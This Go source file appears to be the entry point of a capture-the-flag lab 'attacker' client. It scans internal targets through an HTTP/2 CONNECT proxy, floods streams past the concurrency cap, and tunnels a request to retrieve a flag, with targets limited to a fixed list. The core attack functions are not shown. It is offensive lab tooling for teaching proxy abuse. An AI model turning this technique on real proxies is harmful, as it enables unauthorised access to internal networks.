// lab09 attacker — minimal HTTP/2 CONNECT client.
//
// Controlled-capability tool for the lab ONLY: it opens exactly one h2c
// connection to the proxy and multiplexes CONNECT streams over it. Targets come
// only from a fixed targets file — there is NO CIDR/range expansion, and any
// single -target must already appear in that file.
//
// Modes:
//
//	scan     read the targets file, probe each with the open/closed oracle
//	throttle burst >MAX_CONCURRENT_STREAMS CONNECTs to one held-open target so
//	         the REFUSED_STREAM (throttled) oracle branch actually fires
//	tunnel   open one CONNECT, send an HTTP/1.1 GET as DATA, read the flag
package main

import (
	"bufio"
	"flag"
	"fmt"
	"os"
	"strings"
)

func main() {
	mode := flag.String("mode", "scan", "scan | throttle | tunnel")
	proxy := flag.String("proxy", "proxy:10000", "h2c proxy address")
	targetsFile := flag.String("targets", "targets.txt", "fixed target list (controlled capability)")
	target := flag.String("target", "", "single target for tunnel/throttle (must be in targets file)")
	n := flag.Int("n", 0, "throttle: concurrent CONNECT count (0 = MAX_CONCURRENT_STREAMS+2)")
	flag.Parse()

	targets, err := loadTargets(*targetsFile)
	if err != nil {
		fatal(err)
	}

	c, err := Dial(*proxy)
	if err != nil {
		fatal(err)
	}
	defer c.Close()
	fmt.Printf("# connected h2c to %s ; server MAX_CONCURRENT_STREAMS=%d\n", *proxy, c.maxStreams)

	switch *mode {
	case "scan":
		printResults(c.Scan(targets))
	case "throttle":
		auth := pickTarget(*target, targets)
		requireInTargets(auth, targets, *targetsFile)
		count := *n
		if count == 0 {
			count = int(c.maxStreams) + 2
		}
		fmt.Printf("# bursting %d concurrent CONNECT to %s (cap=%d)\n", count, auth, c.maxStreams)
		printResults(c.Throttle(auth, count))
	case "tunnel":
		auth := pickTarget(*target, targets)
		requireInTargets(auth, targets, *targetsFile)
		body, err := c.Tunnel(auth)
		if err != nil {
			fatal(err)
		}
		fmt.Print(body)
		if !strings.Contains(body, "LAB09{") {
			fmt.Fprintln(os.Stderr, "# no flag in tunnel response")
			os.Exit(2)
		}
	default:
		fatal(fmt.Errorf("unknown mode %q", *mode))
	}
}

func printResults(rs []Result) {
	for _, r := range rs {
		fmt.Printf("%-22s %-10s %s\n", r.Target, r.Status, r.Detail)
	}
}

// loadTargets reads the fixed target list. Blank lines and # comments ignored.
func loadTargets(path string) ([]string, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer f.Close()
	var out []string
	sc := bufio.NewScanner(f)
	for sc.Scan() {
		line := strings.TrimSpace(sc.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		out = append(out, line)
	}
	if err := sc.Err(); err != nil {
		return nil, err
	}
	if len(out) == 0 {
		return nil, fmt.Errorf("no targets in %s", path)
	}
	return out, nil
}

// pickTarget defaults to the first fixed target when none is supplied.
func pickTarget(target string, targets []string) string {
	if target == "" {
		return targets[0]
	}
	return target
}

// requireInTargets enforces controlled capability: a -target must be listed.
func requireInTargets(target string, targets []string, path string) {
	for _, t := range targets {
		if t == target {
			return
		}
	}
	fatal(fmt.Errorf("target %q not in %s (controlled capability: no arbitrary destinations)", target, path))
}

func fatal(err error) {
	fmt.Fprintln(os.Stderr, "error:", err)
	os.Exit(1)
}
